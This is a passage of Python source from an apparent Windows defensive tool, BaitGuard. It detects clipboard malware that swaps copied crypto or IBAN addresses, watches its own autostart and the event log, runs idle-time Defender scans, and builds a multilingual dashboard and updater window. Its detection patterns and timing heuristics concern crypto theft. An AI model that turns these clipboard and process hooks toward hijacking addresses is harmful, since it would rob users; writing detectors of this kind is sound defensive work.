    ("Solana", r"[1-9A-HJ-NP-Za-km-z]{32,44}"),
    ("IBAN", r"[A-Z]{2}\d{2}[A-Z0-9]{11,30}"),
)


def address_kind(text):
    t = (text or "").strip()
    if len(t) > 130:
        return None
    for kind, pattern in ADDRESS_PATTERNS:
        if re.fullmatch(pattern, t.replace(" ", "") if kind == "IBAN" else t):
            return kind
    return None


def clipper_swap(old, new, seconds, user_input=True):
    """Was an address replaced by another of the same kind - immediately (1.5 s) or without the user
    using keyboard/mouse in between (up to 60 s)? Without input only a program can have copied;
    a thief who simply waits 2 s would otherwise go unnoticed."""
    kind = address_kind(old)
    if (kind and (seconds <= 1.5 or not user_input and seconds <= 60) and address_kind(new) == kind
            and old.strip() != new.strip()):
        return kind
    return None


def _clip_text():
    import win32clipboard
    for _ in range(20):
        try:
            win32clipboard.OpenClipboard()
        except Exception:
            time.sleep(0.005)
            continue
        try:
            if win32clipboard.IsClipboardFormatAvailable(win32clipboard.CF_UNICODETEXT):
                return win32clipboard.GetClipboardData(win32clipboard.CF_UNICODETEXT)
            return None
        except Exception:
            return None
        finally:
            win32clipboard.CloseClipboard()
    return None


def clipboard_guard(watcher):
    import psutil
    import win32clipboard
    import win32process
    user32 = ctypes.windll.user32
    seq = user32.GetClipboardSequenceNumber()
    last, last_t = _clip_text(), time.time()

    def on_change():
        nonlocal seq, last, last_t
        s = user32.GetClipboardSequenceNumber()
        if s == seq:
            return  # e.g. our own clearing
        seq = s
        if not SETTINGS["guard_clipboard"]:
            return
        text, now = _clip_text(), time.time()
        if text is None:
            return
        kind = clipper_swap(last or "", text, now - last_t, idle_seconds() < now - last_t)
        if kind:
            hwnd = user32.GetClipboardOwner()
            pid = win32process.GetWindowThreadProcessId(hwnd)[1] if hwnd else 0
            try:
                exe = psutil.Process(pid).exe() if pid else ""
            except psutil.Error:
                exe = ""
            # clear instead of writing back: this way a wrong address is never pasted
            try:
                win32clipboard.OpenClipboard()
                win32clipboard.EmptyClipboard()
                win32clipboard.CloseClipboard()
            except Exception:
                pass
            seq = user32.GetClipboardSequenceNumber()
            what = (f"hat deine kopierte {kind}-Adresse gegen eine fremde ausgetauscht (Krypto-Dieb). "
                    "Zwischenablage geleert - kopiere die Adresse neu und pruefe sie")
            log(f"Zwischenablage: {kind} {last.strip()!r} -> {text.strip()!r}")
            if pid:
                watcher._act({"id": 0, "provider": "BaitGuard", "object": "Zwischenablage", "pid": pid,
                              "process": exe, "mask": 0, "failed": False, "time": None, "data": {}}, what, True)
            else:
                watcher.report("Zwischenablage", what)
            return
        last, last_t = text, now

    try:  # Windows reports every change itself: no polling 100x per second, the thread sleeps otherwise
        import win32api, win32con, win32gui

        def wndproc(hwnd, msg, wp, lp):
            if msg == 0x031D:  # WM_CLIPBOARDUPDATE
                try:
                    on_change()
                except Exception as e:  # an error must not end the watchdog
                    log(f"Zwischenablage-Pruefung fehlgeschlagen: {e!r}")
                return 0
            return win32gui.DefWindowProc(hwnd, msg, wp, lp)

        wc = win32gui.WNDCLASS()
        wc.lpfnWndProc, wc.lpszClassName, wc.hInstance = wndproc, "BaitGuardClipboard", win32api.GetModuleHandle(None)
        win32gui.RegisterClass(wc)
        hwnd = win32gui.CreateWindow(wc.lpszClassName, "", 0, 0, 0, 0, 0, win32con.HWND_MESSAGE, 0, wc.hInstance, None)
        if not user32.AddClipboardFormatListener(hwnd):
            raise OSError("AddClipboardFormatListener")
        win32gui.PumpMessages()
    except Exception as e:
        log(f"Zwischenablage-Ereignisse nicht verfuegbar, frage stattdessen ab: {e!r}")
        while not STOPPING.is_set():
            time.sleep(0.01)
            try:
                on_change()
            except Exception as e2:
                log(f"Zwischenablage-Pruefung fehlgeschlagen: {e2!r}")


def guard_loop(watcher):
    """Every 15 s: check and repair baits, their auditing, the Windows setting, the event log service and
    autostart."""
    import psutil
    while not STOPPING.is_set():
        time.sleep(CHECK_SECONDS)
        with GUARD_LOCK:
            if STOPPING.is_set():
                return
            try:
                guard_pass(watcher, psutil)
            except Exception as e:
                log(f"Selbstpruefung fehlgeschlagen: {e!r}")


def sysmon_running(psutil):
    for name in ("Sysmon64", "Sysmon"):
        try:
            if psutil.win_service_get(name).status() == "running":
                return True
        except psutil.Error:
            pass
    return False


def guard_pass(watcher, psutil):
    state, problems = install_baits()
    watcher.update(state)
    if psutil.win_service_get("EventLog").status() != "running":
        problems.append(("Windows-Ereignisprotokoll-Dienst", "laeuft nicht - BaitGuard ist blind", True))
    if watcher.broken:  # subscription to the event log broke: subscribe again, replay the gap
        watcher.broken = False
        since = datetime.datetime.now(datetime.timezone.utc) - datetime.timedelta(seconds=CHECK_SECONDS * 2)
        watcher.start()
        watcher.replay_since(since)
        problems.append(("Ueberwachung", "war kurz unterbrochen - neu verbunden", False))
    if not task_exists():
        set_autostart(True)
        problems.append(("BaitGuard-Autostart", "war geloescht - wieder eingerichtet", True))
    for name in check_foreign_edits((SETTINGS_FILE, ALLOWED)):
        problems.append((name, "wurde von aussen geaendert - zurueckgesetzt", True))
    if watcher.sysmon_sub:  # admin malware likes to stop/remove Sysmon: then process monitoring would be blind
        alive = sysmon_running(psutil)
        if not alive and watcher.sysmon_alive:
            problems.append(("Sysmon", "laeuft nicht mehr - Prozess-Ueberwachung ist blind (Angriff?)", True))
        watcher.sysmon_alive = alive
    for problem in problems:
        watcher.report(*problem)
    for extra in (audit_real_stores, lambda w: idle_full_scan(w, psutil)):
        try:  # extra checks must not abort the self-check
            extra(watcher)
        except Exception as e:
            log(f"Zusatzpruefung fehlgeschlagen: {e!r}")
    mark_seen(datetime.datetime.now(datetime.timezone.utc))


class _LastInput(ctypes.Structure):
    _fields_ = [("cbSize", ctypes.c_uint), ("dwTime", ctypes.c_uint)]


def idle_seconds():
    li = _LastInput(ctypes.sizeof(_LastInput), 0)
    if not ctypes.windll.user32.GetLastInputInfo(ctypes.byref(li)):
        return 0
    return ((ctypes.windll.kernel32.GetTickCount() - li.dwTime) & 0xFFFFFFFF) / 1000


def fullscreen_app():
    """Fullscreen game/presentation in the foreground? Unclear -> yes (better not scan)."""
    state = ctypes.c_int(0)
    if ctypes.windll.shell32.SHQueryUserNotificationState(ctypes.byref(state)) != 0:
        return True
    return state.value in (2, 3, 4)  # BUSY, D3D fullscreen, presentation


def foreground_busy(psutil):
    """Is the foreground window computing (game with controller, video)? GetLastInputInfo does not see gamepads."""
    pid = ctypes.c_ulong(0)
    ctypes.windll.user32.GetWindowThreadProcessId(ctypes.windll.user32.GetForegroundWindow(), ctypes.byref(pid))
    try:
        return bool(pid.value) and psutil.Process(pid.value).cpu_percent(interval=1) > 5
    except psutil.Error:
        return False


def last_full_scan():
    r = powershell("$t=(Get-MpComputerStatus -ErrorAction Stop).FullScanEndTime;"
                   "if ($t) { $t.ToUniversalTime().ToString('o') }", ("Defender",),
                   capture_output=True, text=True, check=True, timeout=120, creationflags=subprocess.CREATE_NO_WINDOW)
    out = r.stdout.strip()
    return datetime.datetime.fromisoformat(out[:26]).replace(tzinfo=datetime.timezone.utc) if out else None


def idle_full_scan(watcher, psutil):
    """A Defender full scan once a month - only when nobody sits at the PC (games should not stutter)."""
    if not SETTINGS["full_scan"]:
        return
    batt = psutil.sensors_battery()
    if (FULL_SCAN["running"] or not os.path.isfile(MPCMDRUN) or idle_seconds() < 900 or fullscreen_app()
            or batt is not None and not batt.power_plugged or foreground_busy(psutil)):
        return
    now = datetime.datetime.now(datetime.timezone.utc)
    if time.time() - FULL_SCAN["checked"] >= 3600:
        FULL_SCAN["checked"] = time.time()
        try:
            FULL_SCAN["last"] = last_full_scan()
        except (OSError, ValueError, subprocess.SubprocessError) as e:
            FULL_SCAN["last"] = now  # unknown: better not scan, ask again in an hour
            log(f"Defender-Status nicht lesbar: {e!r}")
    if full_scan_due(FULL_SCAN["last"], now, SETTINGS["full_scan_days"]):
        FULL_SCAN["running"] = True
        threading.Thread(target=run_full_scan, args=(watcher,), daemon=True).start()


def run_full_scan(watcher):
    import psutil
    log("Monatlicher Defender-Vollscan gestartet (PC ist unbenutzt)")
    try:
        p = subprocess.Popen([MPCMDRUN, "-Scan", "-ScanType", "2"], stdout=subprocess.DEVNULL,
                             stderr=subprocess.DEVNULL, creationflags=subprocess.CREATE_NO_WINDOW)
        while p.poll() is None and not STOPPING.wait(5):
            if idle_seconds() < 60 or fullscreen_app() or foreground_busy(psutil):  # user is back: do not slow down the PC
                subprocess.run([MPCMDRUN, "-Scan", "-Cancel"], capture_output=True,
                               creationflags=subprocess.CREATE_NO_WINDOW)
                log("Defender-Vollscan abgebrochen - PC wird wieder benutzt, naechster Versuch im Leerlauf")
                return
        if p.returncode == 2:
            watcher.report("Defender-Vollscan", "hat Schadsoftware gefunden und entfernt - Details in "
                                                "Windows-Sicherheit > Schutzverlauf")
        else:
            log(f"Defender-Vollscan beendet (Code {p.returncode})")
        FULL_SCAN["last"] = datetime.datetime.now(datetime.timezone.utc)  # also on error: next time only in 30 days
    finally:
        FULL_SCAN["running"] = False


# ---------------------------------------------------------------- user interface

BG, CARD, FG, MUTED, RED, GREEN = "#0f1115", "#1a1d24", "#e8eaf0", "#8a90a0", "#ff4d5e", "#3ddc84"


def other_instance_running():
    """Is another BaitGuard really running? (Malware could also have created the mutex.)"""
    import psutil
    me = os.getpid()
    exes = {os.path.normcase(sys.executable), os.path.normcase(OWN_EXE)}  # also: copy started from dist_new
    for p in psutil.process_iter(["exe", "pid", "create_time"]):
        if p.info["pid"] != me and p.info["exe"] and os.path.normcase(p.info["exe"]) in exes:
            if not getattr(sys, "frozen", False):
                try:  # development mode: count only python processes with this script
                    if not any(a.endswith("baitguard.py") for a in p.cmdline()):
                        continue
                except psutil.Error:
                    continue
            # Suspended/hung BaitGuard (e.g. suspended by admin): no longer ticks -> replace it.
            # Only in the finished build and only once the other process has run longer than HEARTBEAT_STALE
            # (otherwise the per-minute task would kill an instance that is just starting = flapping).
            if (getattr(sys, "frozen", False) and not heartbeat_fresh()
                    and time.time() - (p.info["create_time"] or 0) > HEARTBEAT_STALE):
                try:
                    p.kill()
                    log(f"Haengende/angehaltene Instanz (PID {p.info['pid']}) ersetzt - Schutz uebernimmt diese Instanz")
                    continue
                except psutil.Error:
                    pass
            return True
    return False


def msgbox(text, flags=0x10):
    """Windows message box (always on top). 0x10 = error, 0x40 = info."""
    return ctypes.windll.user32.MessageBoxW(None, text, "BaitGuard", flags | 0x40000)


WIN_LANG = {0x07: "de", 0x09: "en", 0x0A: "es", 0x0C: "fr", 0x10: "it", 0x13: "nl", 0x16: "pt", 0x15: "pl", 0x1F: "tr", 0x19: "ru"}


def ui_lang():
    """Windows language if BaitGuard supports it, else English."""
    return WIN_LANG.get(ctypes.windll.kernel32.GetUserDefaultUILanguage() & 0x3FF, "en")


def cur_lang():
    """Chosen language, for "auto" the one of Windows."""
    return SETTINGS["language"] if SETTINGS["language"] != "auto" else ui_lang()


# message boxes outside the dashboard: (update in wrong place, baits failed, start from Explorer)
MSG_KEYS = ("update_place", "baits_failed", "start_explorer")
MSG_TEXT = {lang: dict(zip(MSG_KEYS, texts, strict=True)) for lang, texts in {
    "de": ("Update abgebrochen: BaitGuard.exe liegt nicht an einem erlaubten Ort.",
           "Köder konnten nicht ausgelegt werden:",
           "BaitGuard bitte per Doppelklick im Explorer starten, nicht aus einer anderen App heraus."),
    "en": ("Update cancelled: BaitGuard.exe is not in an allowed location.",
           "Baits could not be planted:",
           "Please start BaitGuard with a double-click in Explorer, not from another app."),
    "es": ("Actualización cancelada: BaitGuard.exe no está en una ubicación permitida.",
           "No se pudieron colocar los cebos:",
           "Inicia BaitGuard con doble clic en el Explorador, no desde otra aplicación."),
    "fr": ("Mise à jour annulée : BaitGuard.exe n'est pas à un emplacement autorisé.",
           "Les appâts n'ont pas pu être placés :",
           "Lancez BaitGuard par un double-clic dans l'Explorateur, pas depuis une autre application."),
    "it": ("Aggiornamento annullato: BaitGuard.exe non si trova in una posizione consentita.",
           "Impossibile posizionare le esche:",
           "Avvia BaitGuard con un doppio clic in Esplora file, non da un'altra app."),
    "nl": ("Update geannuleerd: BaitGuard.exe staat niet op een toegestane locatie.",
           "Lokbestanden konden niet worden geplaatst:",
           "Start BaitGuard met een dubbelklik in Verkenner, niet vanuit een andere app."),
    "pt": ("Atualização cancelada: BaitGuard.exe não está em um local permitido.",
           "Não foi possível colocar as iscas:",
           "Inicie o BaitGuard com um clique duplo no Explorador, não a partir de outro aplicativo."),
    "pl": ("Aktualizacja przerwana: BaitGuard.exe nie znajduje się w dozwolonym miejscu.",
           "Nie udało się rozmieścić przynęt:",
           "Uruchom BaitGuard dwuklikiem w Eksploratorze, nie z innej aplikacji."),
    "tr": ("Güncelleme iptal edildi: BaitGuard.exe izin verilen bir konumda değil.",
           "Yemler yerleştirilemedi:",
           "BaitGuard'ı başka bir uygulamadan değil, Dosya Gezgini'nde çift tıklayarak başlatın."),
    "ru": ("Обновление отменено: BaitGuard.exe находится в недопустимом месте.",
           "Не удалось разместить приманки:",
           "Запустите BaitGuard двойным щелчком в Проводнике, а не из другого приложения."),
}.items()}


def say(key):
    """Message box text in the UI language (English if the language is unknown)."""
    try:
        lang = cur_lang()
    except Exception:  # settings not loaded yet
        lang = ui_lang()
    return MSG_TEXT.get(lang, MSG_TEXT["en"])[key]


WEEKLY_HITS = ("EINGEFROREN", "BEENDET", "MANIPULATION", "nur gewarnt", "nachgemeldet", "Explorer neu gestartet")


def weekly_summary(lines, now):
    """(harmless accesses, hits) of the last 7 days from the events.log lines."""
    since = now - datetime.timedelta(days=7)
    infos = hits = 0
    for line in lines:
        try:
            t = datetime.datetime.strptime(line[:19], "%Y-%m-%d %H:%M:%S")
        except ValueError:
            continue
        if t < since:
            continue
        rest = line[21:]
        if rest.startswith(("Info:", "INFO:")):
            infos += 1
        elif rest.startswith(WEEKLY_HITS):
            hits += 1
    return infos, hits


def weekly_due(now):
    """Is a weekly report due? First call: only remember the start time (first report in 7 days)."""
    try:
        with open(WEEKLY) as f:
            last = datetime.datetime.fromisoformat(f.read().strip())
        if now - last < datetime.timedelta(days=7):
            return False
    except (OSError, ValueError):
        last = None
    with open(WEEKLY, "w") as f:
        f.write(now.isoformat())
    return last is not None


# ---------------------------------------------------------------- window without Windows title bar
_KEEP = []  # callback functions must never be freed by the garbage collector (otherwise crash)
def _cloak(win, on):
    """DWM cloaking: the window exists and WebView2 draws, but it is not visible (no black flash)."""
    h = ctypes.c_void_p(win.native.Handle.ToInt64())
    dwm = ctypes.windll.dwmapi
    dwm.DwmSetWindowAttribute(h, 3, ctypes.byref(ctypes.c_int(1)), 4)  # without fade-in/out animation
    dwm.DwmSetWindowAttribute(h, 13, ctypes.byref(ctypes.c_int(1 if on else 0)), 4)  # DWMWA_CLOAK


def taskbar_button(win, on):
    """Remove/restore the taskbar button of a visible (only cloaked) window: cloaking alone leaves it there."""
    ole = ctypes.windll.ole32
    ole.CoInitialize(None)
    clsid, iid, obj = (ctypes.c_byte * 16)(), (ctypes.c_byte * 16)(), ctypes.c_void_p()
    ole.CLSIDFromString("{56FDF344-FD6D-11d0-958A-006097C9A090}", clsid)  # CLSID_TaskbarList
    ole.CLSIDFromString("{56FDF342-FD6D-11d0-958A-006097C9A090}", iid)  # IID_ITaskbarList
    if ole.CoCreateInstance(clsid, None, 1, iid, ctypes.byref(obj)) != 0:
        raise OSError("TaskbarList not available")
    vt = ctypes.cast(ctypes.cast(obj, ctypes.POINTER(ctypes.c_void_p))[0], ctypes.POINTER(ctypes.c_void_p))
    call = lambda i, *a: ctypes.WINFUNCTYPE(ctypes.c_long, ctypes.c_void_p, *[ctypes.c_void_p] * len(a))(vt[i])(obj, *a)
    try:
        call(3)  # HrInit
        call(4 if on else 5, ctypes.c_void_p(win.native.Handle.ToInt64()))  # AddTab / DeleteTab
    finally:
        call(2)  # Release


def park(win, on):
    """Hide/show the dashboard via DWM cloaking instead of hide(): WebView2 keeps its finished image and is
    there right away when opened (after hide() it was black for ~1 s). The page pauses itself meanwhile (window.__bgPause)."""
    _cloak(win, on)
    try:
        taskbar_button(win, not on)
    except Exception as e:
        log(f"Taskleisten-Knopf nicht umgeschaltet: {e!r}")


def pass_focus(win):
    """A cloaked window must not keep keyboard focus: hand it to the next visible window."""
    u = ctypes.WinDLL("user32")
    u.GetForegroundWindow.restype = u.GetWindow.restype = ctypes.c_void_p
    u.GetWindow.argtypes = [ctypes.c_void_p, ctypes.c_uint]
    u.IsWindowVisible.argtypes = u.IsIconic.argtypes = u.GetWindowTextLengthW.argtypes = [ctypes.c_void_p]
    u.SetForegroundWindow.argtypes = [ctypes.c_void_p]
    me = win.native.Handle.ToInt64()
    if u.GetForegroundWindow() != me:
        return
    h = me
    for _ in range(500):
        h = u.GetWindow(h, 2)  # GW_HWNDNEXT
        if not h:
            break
        cloaked = ctypes.c_int(0)
        ctypes.windll.dwmapi.DwmGetWindowAttribute(ctypes.c_void_p(h), 14, ctypes.byref(cloaked), 4)  # DWMWA_CLOAKED
        if (u.IsWindowVisible(h) and not u.IsIconic(h) and not cloaked.value and u.GetWindowTextLengthW(h)
                and not u.GetWindow(h, 4)):  # GW_OWNER: no child windows/tooltips
            u.SetForegroundWindow(h)
            break


def show_cloaked(win, fallback):
    """Open a window (created with hidden=True) cloaked; bring_in shows it as soon as the content is drawn.
    Hidden, WebView2 draws nothing; uncloaked it would be black for ~1 s. fallback: show at the latest then."""
    def run():
        for _ in range(6000):  # cold start of the .exe (loading .NET) can take many seconds
            if win.native is not None:
                break
            time.sleep(0.01)
        try:
            _cloak(win, True)
        except Exception as e:
            log(f"Fenster nicht getarnt: {e!r}")
        try:
            win.show()  # hidden, WebView2 never loads the page: without show() everything waits forever
        except Exception as e:
            log(f"Fenster nicht gezeigt: {e!r}")
        time.sleep(fallback)
        bring_in(win)  # safety net: an alarm must appear even if the page never reports ready
    threading.Thread(target=run, daemon=True).start()


def bring_in(win):
    try:
        if win.native is not None:
            _cloak(win, False)
    except Exception as e:
        log(f"Fenster nicht enttarnt: {e!r}")


def resizable_frameless(win):
    """Window without Windows bar (the page draws it itself in the design), but with edge dragging, maximize
    and snapping: frame style back on, remove the gray top frame band via WM_NCCALCSIZE."""
    import ctypes.wintypes as wt

    class NCCALC(ctypes.Structure):
        _fields_ = [("rgrc", wt.RECT * 3), ("lppos", ctypes.c_void_p)]

    def apply():
        try:
            u = ctypes.WinDLL("user32", use_last_error=True)  # own function objects: other calls stay untouched
            u.GetWindowLongPtrW.restype = u.SetWindowLongPtrW.restype = ctypes.c_ssize_t
            u.GetWindowLongPtrW.argtypes = [ctypes.c_void_p, ctypes.c_int]
            u.SetWindowLongPtrW.argtypes = [ctypes.c_void_p, ctypes.c_int, ctypes.c_ssize_t]
            u.CallWindowProcW.restype = ctypes.c_ssize_t
            u.CallWindowProcW.argtypes = [ctypes.c_ssize_t, ctypes.c_void_p, ctypes.c_uint, ctypes.c_size_t, ctypes.c_ssize_t]
            u.SetWindowPos.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_int, ctypes.c_int, ctypes.c_int,
                                       ctypes.c_int, ctypes.c_uint]
            u.IsZoomed.argtypes = [ctypes.c_void_p]
            hwnd = win.native.Handle.ToInt64()
            old = u.GetWindowLongPtrW(hwnd, -4)  # GWLP_WNDPROC

            def proc(h, msg, wp, lp):
                try:
                    if msg == 0x83 and wp:  # WM_NCCALCSIZE: window area = page area, no band on top
                        p = ctypes.cast(lp, ctypes.POINTER(NCCALC)).contents
                        top = p.rgrc[0].top
                        r = u.CallWindowProcW(old, h, msg, wp, lp)
                        if not u.IsZoomed(h):  # when maximized Windows subtracts the screen edge itself
                            p.rgrc[0].top = top
                        return r
                except Exception:
                    pass
                return u.CallWindowProcW(old, h, msg, wp, lp)

            WNDPROC = ctypes.WINFUNCTYPE(ctypes.c_ssize_t, ctypes.c_void_p, ctypes.c_uint, ctypes.c_size_t, ctypes.c_ssize_t)
            cb = WNDPROC(proc)
            _KEEP.append(cb)
            style = u.GetWindowLongPtrW(hwnd, -16)  # GWL_STYLE: + THICKFRAME | MAXIMIZEBOX | MINIMIZEBOX
            u.SetWindowLongPtrW(hwnd, -16, style | 0x40000 | 0x10000 | 0x20000)
            u.SetWindowLongPtrW(hwnd, -4, ctypes.cast(cb, ctypes.c_void_p).value)
            u.SetWindowPos(hwnd, None, 0, 0, 0, 0, 0x27)  # NOMOVE | NOSIZE | NOZORDER | FRAMECHANGED
            ctypes.windll.dwmapi.DwmSetWindowAttribute(ctypes.c_void_p(hwnd), 3, ctypes.byref(ctypes.c_int(1)), 4)  # no fade-in/out effect when opening
        except Exception as e:
            log(f"Fensterrahmen nicht angepasst: {e!r}")
    win.events.loaded += apply


# ---------------------------------------------------------------- update window (instead of a black CMD window)
# Order: title, stop protection, replace files, update monitoring, start, done, error, close
UPDATER_TEXT = {
    "en": ("Updating BaitGuard", "Stopping protection", "Replacing files", "Updating monitoring", "Starting BaitGuard",
           "Done - BaitGuard is running", "Update failed", "Close"),
    "de": ("BaitGuard wird aktualisiert", "Schutz wird beendet", "Dateien werden ersetzt", "Überwachung wird aktualisiert",
           "BaitGuard wird gestartet", "Fertig – BaitGuard läuft", "Update fehlgeschlagen", "Schließen"),
    "es": ("Actualizando BaitGuard", "Deteniendo la protección", "Reemplazando archivos", "Actualizando la supervisión",
           "Iniciando BaitGuard", "Listo: BaitGuard está en marcha", "Error en la actualización", "Cerrar"),
    "fr": ("Mise à jour de BaitGuard", "Arrêt de la protection", "Remplacement des fichiers", "Mise à jour de la surveillance",
           "Démarrage de BaitGuard", "Terminé – BaitGuard est actif", "Échec de la mise à jour", "Fermer"),
    "it": ("Aggiornamento di BaitGuard", "Arresto della protezione", "Sostituzione dei file", "Aggiornamento del monitoraggio",
           "Avvio di BaitGuard", "Fatto – BaitGuard è attivo", "Aggiornamento non riuscito", "Chiudi"),
    "nl": ("BaitGuard wordt bijgewerkt", "Beveiliging wordt gestopt", "Bestanden worden vervangen", "Bewaking wordt bijgewerkt",
           "BaitGuard wordt gestart", "Klaar – BaitGuard draait", "Bijwerken mislukt", "Sluiten"),
    "pt": ("Atualizando o BaitGuard", "Parando a proteção", "Substituindo arquivos", "Atualizando o monitoramento",
           "Iniciando o BaitGuard", "Pronto – o BaitGuard está em execução", "Falha na atualização", "Fechar"),
    "pl": ("Aktualizacja BaitGuard", "Zatrzymywanie ochrony", "Zastępowanie plików", "Aktualizacja monitorowania",
           "Uruchamianie BaitGuard", "Gotowe – BaitGuard działa", "Aktualizacja nie powiodła się", "Zamknij"),
    "tr": ("BaitGuard güncelleniyor", "Koruma durduruluyor", "Dosyalar değiştiriliyor", "İzleme güncelleniyor",
           "BaitGuard başlatılıyor", "Tamam – BaitGuard çalışıyor", "Güncelleme başarısız", "Kapat"),
    "ru": ("Обновление BaitGuard", "Остановка защиты", "Замена файлов", "Обновление мониторинга",
           "Запуск BaitGuard", "Готово – BaitGuard работает", "Не удалось обновить", "Закрыть"),
}

# Buttons: pause, resume, stop, hint while paused, message after stop
UPDATER_BTN = {
    "en": ("Pause installation", "Resume installation", "Stop installation", "Paused - protection stays off until you resume or stop.",
           "Stopped - the old version is running again"),
    "de": ("Installation pausieren", "Installation fortsetzen", "Installation stoppen", "Pausiert – der Schutz bleibt aus, bis du fortsetzt oder stoppst.",
           "Gestoppt – die alte Version läuft wieder"),
    "es": ("Pausar instalación", "Reanudar instalación", "Detener instalación", "En pausa: la protección sigue apagada hasta que reanudes o detengas.",
           "Detenido: la versión anterior vuelve a funcionar"),
    "fr": ("Mettre en pause", "Reprendre l'installation", "Arrêter l'installation", "En pause : la protection reste coupée jusqu'à la reprise ou l'arrêt.",
           "Arrêté : l'ancienne version fonctionne à nouveau"),
    "it": ("Metti in pausa", "Riprendi installazione", "Interrompi installazione", "In pausa: la protezione resta spenta finché non riprendi o interrompi.",
           "Interrotto: la versione precedente è di nuovo attiva"),
    "nl": ("Installatie pauzeren", "Installatie hervatten", "Installatie stoppen", "Gepauzeerd – de beveiliging blijft uit tot je hervat of stopt.",
           "Gestopt – de oude versie draait weer"),
    "pt": ("Pausar instalação", "Retomar instalação", "Parar instalação", "Em pausa: a proteção fica desligada até você retomar ou parar.",
           "Parado: a versão antiga está em execução novamente"),
    "pl": ("Wstrzymaj instalację", "Wznów instalację", "Zatrzymaj instalację", "Wstrzymano – ochrona pozostaje wyłączona do wznowienia lub zatrzymania.",
           "Zatrzymano – stara wersja znów działa"),
    "tr": ("Kurulumu duraklat", "Kuruluma devam et", "Kurulumu durdur", "Duraklatıldı – devam edene veya durdurana kadar koruma kapalı kalır.",
           "Durduruldu – eski sürüm yeniden çalışıyor"),
    "ru": ("Приостановить установку", "Продолжить установку", "Остановить установку", "Пауза – защита выключена, пока вы не продолжите или не остановите.",
           "Остановлено – снова работает старая версия"),
}

UPDATER_HTML = r"""<!doctype html><html><head><meta charset="utf-8"><style>
:root{--bg:#070910;--text:#eef1fa;--muted:#9aa3b8;--green:#3ddc84;--red:#ff4d5e}
*{box-sizing:border-box}html,body{margin:0;height:100%}
body{background:var(--bg);color:var(--text);font-family:"Segoe UI Variable Text","Segoe UI",system-ui,sans-serif;overflow:hidden;user-select:none}
.aurora{position:fixed;inset:-20%;filter:blur(70px) saturate(140%);opacity:.75;pointer-events:none}
.aurora i{position:absolute;border-radius:50%}
.aurora i:nth-child(1){width:46vw;height:46vw;left:8%;top:6%;background:#2b5cff}
.aurora i:nth-child(2){width:38vw;height:38vw;right:6%;top:18%;background:#7a3cff}
.aurora i:nth-child(3){width:34vw;height:34vw;left:30%;bottom:0;background:#00c2a8}
.titlebar{position:relative;z-index:3;height:38px;display:flex;align-items:center;gap:8px;padding-left:14px;background:rgba(255,255,255,.04);border-bottom:1px solid rgba(255,255,255,.08)}
.titlebar span{font-size:12.5px;font-weight:600;color:var(--muted);flex:1}
.titlebar button{all:unset;display:none;width:46px;height:38px;place-items:center;font:10px "Segoe Fluent Icons","Segoe MDL2 Assets";color:var(--text)}
.titlebar button:hover{background:#e5384c}
.card{position:relative;z-index:2;margin:20px;padding:22px 24px;border-radius:22px;background:rgba(255,255,255,.07);border:1px solid rgba(255,255,255,.14);backdrop-filter:blur(24px) saturate(160%);box-shadow:0 10px 40px rgba(0,0,0,.35)}
h1{font-size:18px;margin:0 0 14px;font-weight:600}
.s{display:flex;align-items:center;gap:12px;padding:7px 0;color:var(--muted);font-size:14px}
.s.run,.s.ok{color:var(--text)}
.ic{width:20px;height:20px;border-radius:50%;border:2px solid rgba(255,255,255,.22);flex:none;display:grid;place-items:center;font-size:11px;font-weight:700;font-style:normal}
.run .ic{border-top-color:#5b8cff;animation:sp .8s linear infinite}
.pz .ic{animation:none;background:#ffb020;border-color:#ffb020}
.pz .ic::after{content:"";width:8px;height:9px;background:linear-gradient(90deg,#3a2600 0 3px,transparent 3px 5px,#3a2600 5px)}
.pz span{color:#ffb020}
.ok .ic{background:var(--green);border-color:var(--green);color:#06210f}.ok .ic::after{content:"\2713"}
.fail{color:var(--text)}.fail .ic{background:var(--red);border-color:var(--red);color:#fff}.fail .ic::after{content:"\2715"}
@keyframes sp{to{transform:rotate(360deg)}}
#msg{margin-top:12px;font-size:15px;font-weight:600;min-height:22px}#msg.ok{color:var(--green)}#msg.bad{color:var(--red)}#msg.warn{color:#ffb020;font-size:13.5px;font-weight:500}
#ctl{display:flex;gap:10px;margin-top:16px;flex-wrap:wrap}
#ctl button{all:unset;padding:8px 16px;border-radius:999px;background:rgba(255,255,255,.12);border:1px solid rgba(255,255,255,.2);font-size:13px;font-weight:600;cursor:pointer}
#ctl button:hover{background:rgba(255,255,255,.2)}#ctl button.stop:hover{background:rgba(255,77,94,.5);border-color:rgba(255,77,94,.7)}#ctl button:disabled{opacity:.4;cursor:default}
#cl{all:unset;display:none;margin-top:12px;padding:8px 18px;border-radius:999px;background:rgba(255,255,255,.12);border:1px solid rgba(255,255,255,.2);font-size:13px}
</style></head><body>
<div class="aurora"><i></i><i></i><i></i></div>
<div class="titlebar pywebview-drag-region"><svg width="16" height="16" viewBox="0 0 64 64"><path d="M32 4 58 14 54 40 32 60 10 40 6 14Z" fill="#3ddc84"/><path d="M20 32 29 41 45 23" fill="none" stroke="#070910" stroke-width="6"/></svg><span>BaitGuard</span><button id="tb-close" onmousedown="event.stopPropagation()" onclick="pywebview.api.close_win()">&#xE8BB;</button></div>
<div class="card"><h1 id="h"></h1><div id="steps"></div><div id="msg"></div><div id="ctl"><button id="bp"></button><button id="bs" class="stop"></button></div><button id="cl" onclick="pywebview.api.close_win()"></button></div>
<script>
function init(d){document.getElementById('h').textContent=d.title;var box=document.getElementById('steps');box.textContent='';
 d.labels.forEach(function(t,i){var r=document.createElement('div');r.className='s';r.id='s'+i;var ic=document.createElement('i');ic.className='ic';
  var sp=document.createElement('span');sp.textContent=t;r.append(ic,sp);box.append(r);});document.getElementById('cl').textContent=d.close;
 var bp=document.getElementById('bp'),bs=document.getElementById('bs');bp.textContent=d.btn[0];bs.textContent=d.btn[2];
 bp.onclick=function(){pywebview.api.pause_toggle().then(function(p){bp.textContent=p?d.btn[1]:d.btn[0];var m=document.getElementById('msg');m.textContent=p?d.btn[3]:'';m.className=p?'warn':'';PZ=p;document.querySelectorAll('.s.run').forEach(function(e){e.classList.toggle('pz',p);});});};
 bs.onclick=function(){bs.disabled=true;bp.disabled=true;pywebview.api.stop_install();};}
var PZ=false;
function step(i,st){document.getElementById('s'+i).className='s '+st+(PZ&&st=='run'?' pz':'');}
function fin(ok,txt){document.getElementById('ctl').style.display='none';var m=document.getElementById('msg');m.textContent=txt;m.className=ok?'ok':'bad';
 if(!ok){document.getElementById('tb-close').style.display='grid';document.getElementById('cl').style.display='inline-block';}}
</script></body></html>"""


def updater_mode(exe_dir):
